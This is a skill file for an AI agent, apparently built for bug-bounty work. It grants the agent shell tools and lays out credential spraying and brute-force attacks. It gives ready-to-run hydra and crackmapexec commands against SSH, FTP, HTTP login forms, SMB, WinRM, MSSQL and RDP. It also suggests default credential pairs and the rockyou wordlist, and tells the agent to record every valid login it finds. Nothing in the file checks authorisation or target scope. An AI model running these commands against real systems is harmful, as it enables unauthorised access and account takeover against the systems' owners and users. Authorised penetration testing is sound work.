---
name: bb-spray
description: |
  Credential spraying and brute force attacks against discovered services.
  Tests found or common credentials across all discovered services.
argument-hint: "<target> [--users <file>] [--passwords <file>] [--service <svc>]"
allowed-tools:
  - Bash
  - Write
  - Read
  - Glob
  - Grep
---

# Credential Spraying

## Overview
Systematically test credentials across all discovered services. Uses found usernames/passwords from enumeration and common default credentials.

## Service-Specific Attacks

### SSH
```bash
hydra -L users.txt -P passwords.txt ssh://<TARGET> -t 4
```

### FTP
```bash
hydra -L users.txt -P passwords.txt ftp://<TARGET>
```

### HTTP Form
```bash
hydra -L users.txt -P passwords.txt <TARGET> http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"
```

### SMB
```bash
crackmapexec smb <TARGET> -u users.txt -p passwords.txt --continue-on-success
```

### WinRM
```bash
crackmapexec winrm <TARGET> -u users.txt -p passwords.txt
```

### MSSQL
```bash
crackmapexec mssql <TARGET> -u users.txt -p passwords.txt
```

### RDP
```bash
hydra -L users.txt -P passwords.txt rdp://<TARGET> -t 1
```

## Password Lists
- Discovered passwords from enum phase
- Common defaults: admin:admin, root:root, test:test
- rockyou.txt for brute force
- Custom wordlists based on target (company name, domain)

## Output
Track all valid credentials in state file and report.
